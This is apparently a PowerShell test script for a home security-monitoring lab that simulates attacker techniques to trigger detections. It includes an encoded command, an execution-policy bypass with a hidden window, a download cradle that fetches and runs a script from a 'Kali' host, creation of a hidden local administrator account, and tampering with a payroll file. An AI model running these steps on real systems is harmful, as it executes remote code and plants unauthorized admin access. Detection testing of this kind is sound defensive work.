param(
    [Parameter(Mandatory = $true)]
    [ValidateSet("encoded-powershell", "bypass-hidden", "download-cradle", "new-admin", "fim", "cleanup")]
    [string]$Test,
    [string]$KaliIp = "192.168.56.40"
)

switch ($Test) {
    "encoded-powershell" {
        $encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Write-Output 'mini-soc-lab-test'"))
        powershell.exe -NoProfile -EncodedCommand $encoded
    }
    "bypass-hidden" {
        powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Write-Output 'mini-soc-lab-test' | Out-File C:\SOC-Setup\bypass-test.txt"
    }
    "download-cradle" {
        powershell.exe -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('http://$KaliIp`:8000/hello.ps1')"
    }
    "new-admin" {
        # Random throwaway password: the account only exists to trigger detections and is removed by "cleanup"
        $password = -join ((48..57) + (65..90) + (97..122) | Get-Random -Count 16 | ForEach-Object { [char]$_ }) + "!9a"
        net user soc_test $password /add
        net localgroup Administrators soc_test /add
    }
    "fim" {
        Add-Content -Path "C:\Sensitive\payroll.csv" -Value "mallory,99999"
    }
    "cleanup" {
        net localgroup Administrators soc_test /delete 2>$null
        net user soc_test /delete 2>$null
        Set-Content -Path "C:\Sensitive\payroll.csv" -Value "employee,salary`r`nalice,12000`r`nbob,11000"
    }
}
